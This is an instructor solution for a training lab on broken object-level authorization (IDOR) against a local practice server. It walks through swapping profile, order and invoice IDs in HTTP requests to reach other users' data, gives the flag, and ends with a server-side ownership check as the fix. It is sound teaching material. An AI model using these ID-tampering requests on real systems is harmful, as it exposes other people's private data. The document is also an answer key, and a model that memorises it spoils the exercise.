# Lab 3 — Instructor Solution

## 1. Authenticate
Use:
```text
alice / Alice2025!
```

## 2. Map objects
Dashboard reveals Alice's own resources, including an order such as:
```text
ORD-1042
```

Profile:
```text
/profile/alice
```

Order API:
```text
/api/orders/ORD-1042
```

Invoice:
```text
/invoice/INV-1042
```

## 3. Test the profile object
Capture:
```http
GET /profile/alice HTTP/1.1
Host: 127.0.0.1:5000
```

Change only the object:
```http
GET /profile/bob HTTP/1.1
```

The server returns Bob's profile even though Alice is logged in.

This demonstrates broken object-level authorization.

## 4. Test an API object
Normal:
```http
GET /api/orders/ORD-1042 HTTP/1.1
```

Change only the ID:
```http
GET /api/orders/ORD-2088 HTTP/1.1
```

The server returns Bob's order as JSON.

## 5. Reach a privileged object
The administrator-owned invoice is:
```text
/invoice/INV-9001
```

Request it while still authenticated as Alice.

The vulnerable server returns the administrator-owned invoice and the flag:
```text
FLAG{idor_object_level_authorization}
```

A second example exists at:
```text
/api/messages/MSG-900
```
and demonstrates the same authorization failure through an API.

## 6. Root cause
The server checks that a user is logged in but does not check whether that user is authorized to access the requested object.

## 7. Secure design
Before returning an object, verify ownership/permission server-side. For example:

```python
if obj["owner"] != current_user["username"] and current_user["role"] != "Administrator":
    return "Forbidden", 403
```

For production systems, prefer centralized authorization policies rather than scattered route-specific checks.
